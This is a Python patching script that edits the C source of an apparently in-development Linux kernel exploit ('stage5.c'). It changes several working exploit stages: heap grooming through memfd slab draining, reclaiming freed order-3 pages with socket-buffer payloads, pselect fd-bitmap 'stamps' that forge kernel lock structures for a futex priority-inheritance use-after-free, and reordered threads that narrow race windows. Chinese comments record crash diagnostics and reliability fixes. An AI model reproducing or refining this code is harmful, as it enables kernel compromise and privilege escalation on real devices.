# -*- coding: utf-8 -*-
p = r'D:\AI Project\NOH-AN01-Kit\probe\stage5.c'
s = open(p, encoding='utf-8').read()

# 1) globals for aux fds and threads gate
old = '''static uint64_t g_ps_in_t[PSELECT_WORDS], g_ps_out_t[PSELECT_WORDS], g_ps_ex_t[PSELECT_WORDS];
static uint64_t g_ps_in_c[PSELECT_WORDS], g_ps_out_c[PSELECT_WORDS], g_ps_ex_c[PSELECT_WORDS];
static _Atomic uint32_t g_ps_seq;
static _Atomic uint64_t g_ps_t0;
static uint64_t g_cntfrq;'''
new = '''static uint64_t g_ps_in_t[PSELECT_WORDS], g_ps_out_t[PSELECT_WORDS], g_ps_ex_t[PSELECT_WORDS];
static uint64_t g_ps_in_c[PSELECT_WORDS], g_ps_out_c[PSELECT_WORDS], g_ps_ex_c[PSELECT_WORDS];
static _Atomic uint32_t g_ps_seq;
static _Atomic uint64_t g_ps_t0;
static _Atomic int g_threads_start;
static uint64_t g_cntfrq;
static int g_nullfd = -1, g_efd = -1, g_epfd = -1;'''
assert old in s
s = s.replace(old, new, 1)

# 2) insert prepare_stamp_aux before prepare_stamp_fds
anchor = '''/* 把 payload 位图里置 1 的 fd 号全部铺好：'''
aux = '''/* 提前准备好慢 poll 桩（eventfd+epoll）与 /dev/null，并挪到 >=400：
 * 这些文件对象的分配放在页回收/释放之前，避免回收失败时空闲的 order-3 页被
 * kernel stack/task 等后续分配抢走。 */
static int prepare_stamp_aux(void) {
  g_nullfd = open("/dev/null", O_RDONLY | O_CLOEXEC);
  if (g_nullfd < 0) { LOG("[-] open /dev/null errno=%d", errno); return 0; }
  g_efd = eventfd(0, EFD_CLOEXEC | EFD_NONBLOCK);
  if (g_efd < 0) { LOG("[-] eventfd() errno=%d", errno); return 0; }
  uint64_t one = 1;
  if (write(g_efd, &one, 8) != 8) { LOG("[-] eventfd write errno=%d", errno); return 0; }
  g_epfd = epoll_create1(EPOLL_CLOEXEC);
  if (g_epfd < 0) { LOG("[-] epoll_create1() errno=%d", errno); return 0; }
  struct epoll_event ev;
  memset(&ev, 0, sizeof(ev));
  ev.events = EPOLLIN;
  ev.data.u64 = 0x50726f6265ULL;
  if (epoll_ctl(g_epfd, EPOLL_CTL_ADD, g_efd, &ev) != 0) {
    LOG("[-] epoll_ctl(ADD eventfd) errno=%d", errno);
    return 0;
  }
  if (g_nullfd < 400) {
    int nfd = fcntl(g_nullfd, F_DUPFD_CLOEXEC, 400);
    if (nfd >= 0) { close(g_nullfd); g_nullfd = nfd; }
  }
  if (g_epfd < 400) {
    int nfd = fcntl(g_epfd, F_DUPFD_CLOEXEC, 400);
    if (nfd >= 0) { close(g_epfd); g_epfd = nfd; }
  }
  if (g_efd < 400) {
    int nfd = fcntl(g_efd, F_DUPFD_CLOEXEC, 400);
    if (nfd >= 0) { close(g_efd); g_efd = nfd; }
  }
  LOG("[*] stamp aux ready: nullfd=%d epfd=%d efd=%d", g_nullfd, g_epfd, g_efd);
  return 1;
}

/* 把 payload 位图里置 1 的 fd 号全部铺好：'''
assert anchor in s
s = s.replace(anchor, aux, 1)

# 3) replace prepare_stamp_fds to use aux fds
start = s.index('static int prepare_stamp_fds(void) {')
end = s.index('\n}\n\n/* ===================== futex PI 悬空 waiter + 触发', start)
newfn = '''static int prepare_stamp_fds(void) {
  int need[PSELECT_NFDS];
  memset(need, 0, sizeof(need));
  uint64_t *sets[3] = { g_ps_in_t, g_ps_out_t, g_ps_ex_t };
  for (int si = 0; si < 3; si++) {
    for (int w = 0; w < PSELECT_WORDS; w++) {
      uint64_t word = sets[si][w];
      for (int b = 0; b < 64; b++)
        if ((word >> b) & 1ULL) need[w * 64 + b] = 1;
    }
  }

  /* 先挪走 log fd */
  if (g_logfd >= 0 && g_logfd < 400) {
    int nfd = fcntl(g_logfd, F_DUPFD_CLOEXEC, 400);
    if (nfd >= 0) { close(g_logfd); g_logfd = nfd; }
  }
  /* 再挪走回收 socket（后面还要用） */
  for (int p = 0; p < SKB_RECLAIM_PAIRS; p++) {
    for (int i = 0; i < 2; i++) {
      int fd = reclaim_sv[p][i];
      if (fd >= 0 && fd < 400) {
        int nfd = fcntl(fd, F_DUPFD_CLOEXEC, 400);
        if (nfd >= 0) { close(fd); reclaim_sv[p][i] = nfd; }
      }
    }
  }

  if (g_nullfd < 400 || g_epfd < 400) {
    LOG("[-] prepare_stamp_aux not ready (null=%d ep=%d)", g_nullfd, g_epfd);
    return 0;
  }

  int cnt_fast = 0, cnt_slow = 0;
  for (int fd = 0; fd < PSELECT_NFDS; fd++) {
    if (!need[fd]) continue;
    int src = (fd >= 128) ? g_epfd : g_nullfd;
    if (dup2(src, fd) != fd) {
      LOG("[-] dup2(src=%d -> %d) failed errno=%d", src, fd, errno);
      return 0;
    }
    if (fd >= 128) cnt_slow++; else cnt_fast++;
  }
  LOG("[*] stamp fds ready: fast=/dev/null %d fds, slow=epoll %d fds (nullfd=%d epfd=%d efd=%d)",
      cnt_fast, cnt_slow, g_nullfd, g_epfd, g_efd);
  return 1;
}'''
s = s[:start] + newfn + s[end:]

# 4) interleaved drain/reclaim
old = '''  close(memfd_leak);
  memfd_leak = -1;
  log_mm_slabinfo("E:after-leak-close");

  {
    int diag = 0;
    int di = 0;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i += mm_objs_per_slab) {
      if (prepare_ctx.memfds[i] >= 0) {
        close(prepare_ctx.memfds[i]); prepare_ctx.memfds[i] = -1;
        if (diag) {
          char tag[32];
          snprintf(tag, sizeof(tag), "drain#%d", di);
          log_mm_slabinfo(tag);
        }
        di++;
      }
    }
  }
  log_mm_slabinfo("F:after-drain");

  /* ---- 立刻发 reclaim skb ---- */
  int reclaim_want = (int)env_long("STAGE34_RECLAIM_WANT", SKB_RECLAIM_PAIRS * 3);
  int skb_sent = 0;
  for (int i = 0; i < reclaim_want; i++) {
    int pair = i % SKB_RECLAIM_PAIRS;
    ssize_t sent = sendmsg(reclaim_sv[pair][0], &msg, MSG_DONTWAIT);
    if (sent <= 0) break;
    skb_sent++;
  }
  LOG("[*] reclaim sends=%d/%d (payload page %016zx)", skb_sent, reclaim_want, (size_t)page_base);
'''
new = '''  close(memfd_leak);
  memfd_leak = -1;

  /* ---- 边 drain 边发 reclaim skb（关键）----
   * 经验：drain 第 6 次 close 才会把空的 leak slab 页还给 buddy；旧写法把剩余
   * 26 个 close 全跑完才发 skb，窗口内空闲 order-3 页可能被后台/后续分配抢走
   * （实测偶发：trigger 时 fake_lock 页是全 0  -> rt_mutex_adjust_prio_chain+0x28c
   *  读 lock->waiters.rb_leftmost(0)+0x38 崩溃）。
   * 现在每 close 一个 prepare memfd 就立刻发 2 个 payload skb（每次两个 32KB
   * order-3 页），页面一释放就当场被 skb 捕获；最后再补发 STAGE34_RECLAIM_WANT
   * （默认 16）个 skb。总计约 80 sends / 8 对 socket / 每对 10x64KB=640KB < SO_SNDBUF。 */
  int skb_sent = 0, tx = 0;
#define RECLAIM_ONE()                                                      \\
  do {                                                                     \\
    int _pair = tx % SKB_RECLAIM_PAIRS;                                    \\
    tx++;                                                                  \\
    if (sendmsg(reclaim_sv[_pair][0], &msg, MSG_DONTWAIT) > 0) skb_sent++; \\
  } while (0)
  {
    int diag = 0;
    int di = 0;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i += mm_objs_per_slab) {
      if (prepare_ctx.memfds[i] >= 0) {
        close(prepare_ctx.memfds[i]); prepare_ctx.memfds[i] = -1;
        RECLAIM_ONE();
        RECLAIM_ONE();
        if (diag) {
          char tag[32];
          snprintf(tag, sizeof(tag), "drain#%d", di);
          log_mm_slabinfo(tag);
        }
        di++;
      }
    }
  }
  {
    int extra = (int)env_long("STAGE34_RECLAIM_WANT", 16);
    for (int i = 0; i < extra; i++) RECLAIM_ONE();
  }
#undef RECLAIM_ONE
  LOG("[*] reclaim sends=%d (interleaved; payload page %016zx)", skb_sent, (size_t)page_base);
'''
assert old in s
s = s.replace(old, new, 1)

# 5) thread gate
old = '''static void *clean_holder(void *arg) {
  (void)arg;
  pin_to_core(4);
  while (!atomic_load(&g_clean_start)) usleep(500);'''
new = '''static void *clean_holder(void *arg) {
  (void)arg;
  pin_to_core(4);
  while (!atomic_load(&g_threads_start)) usleep(1000);
  while (!atomic_load(&g_clean_start)) usleep(500);'''
assert old in s
s = s.replace(old, new, 1)

old = '''  if (pthread_create(&g_clean_thread, NULL, clean_holder, NULL) != 0) {
    LOG("[-] waiter: pthread_create(clean_holder) failed errno=%d", errno);
    atomic_store(&g_stamp_failed, 1);
    return NULL;
  }

  long r = futex_call(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);'''
new = '''  if (pthread_create(&g_clean_thread, NULL, clean_holder, NULL) != 0) {
    LOG("[-] waiter: pthread_create(clean_holder) failed errno=%d", errno);
    atomic_store(&g_stamp_failed, 1);
    return NULL;
  }
  while (!atomic_load(&g_threads_start)) usleep(1000);

  long r = futex_call(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);'''
assert old in s
s = s.replace(old, new, 1)

old = '''static void *owner_thread(void *arg) {
  (void)arg;
  pin_to_core(1);
  long r = futex_call(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);'''
new = '''static void *owner_thread(void *arg) {
  (void)arg;
  pin_to_core(1);
  while (!atomic_load(&g_threads_start)) usleep(1000);
  long r = futex_call(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);'''
assert old in s
s = s.replace(old, new, 1)

# 6) main reordering
old = '''  if (!prepare_kernel_page()) {
    LOG("[-] prepare_kernel_page failed");
    return 2;
  }

  build_pselect_stamp();
  if (getenv("STAGE34_LOCK_PROBE")) {
    g_ps_in_t[0] = 0x1000ULL;   /* 故意非法：链一旦进入必崩 */
    LOG("[!] LOCK_PROBE: waiter->lock forced to 0x1000");
  }
  if (!prepare_stamp_fds()) {
    LOG("[-] prepare_stamp_fds failed");
    return 3;
  }

  f_wait = 0; f_pi_target = 0; f_pi_chain = 0; f_clean = 0;

  pthread_t owner_t, waiter_t;
  if (pthread_create(&owner_t, NULL, owner_thread, NULL) != 0 ||
      pthread_create(&waiter_t, NULL, waiter_thread, NULL) != 0) {
    LOG("[-] pthread_create failed errno=%d", errno);
    return 4;
  }
'''
new = '''  if (!prepare_stamp_aux()) {
    LOG("[-] prepare_stamp_aux failed");
    return 3;
  }
  f_wait = 0; f_pi_target = 0; f_pi_chain = 0; f_clean = 0;
  /* 线程与它们的 kernel stack / task_struct / 用户栈映射都在释放 order-3 页之前
   * 创建好（等 g_threads_start 才真正跑 futex 流程），避免 payload 页回收后
   * 被 thread stack 等后续分配抢走/清零。 */
  pthread_t owner_t, waiter_t;
  if (pthread_create(&owner_t, NULL, owner_thread, NULL) != 0 ||
      pthread_create(&waiter_t, NULL, waiter_thread, NULL) != 0) {
    LOG("[-] pthread_create failed errno=%d", errno);
    return 4;
  }

  if (!prepare_kernel_page()) {
    LOG("[-] prepare_kernel_page failed");
    return 2;
  }

  build_pselect_stamp();
  if (getenv("STAGE34_LOCK_PROBE")) {
    g_ps_in_t[0] = 0x1000ULL;   /* 故意非法：链一旦进入必崩 */
    LOG("[!] LOCK_PROBE: waiter->lock forced to 0x1000");
  }
  if (!prepare_stamp_fds()) {
    LOG("[-] prepare_stamp_fds failed");
    return 3;
  }
  atomic_store(&g_threads_start, 1);
'''
assert old in s
s = s.replace(old, new, 1)

open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('patched payload reclaim/thread-order')
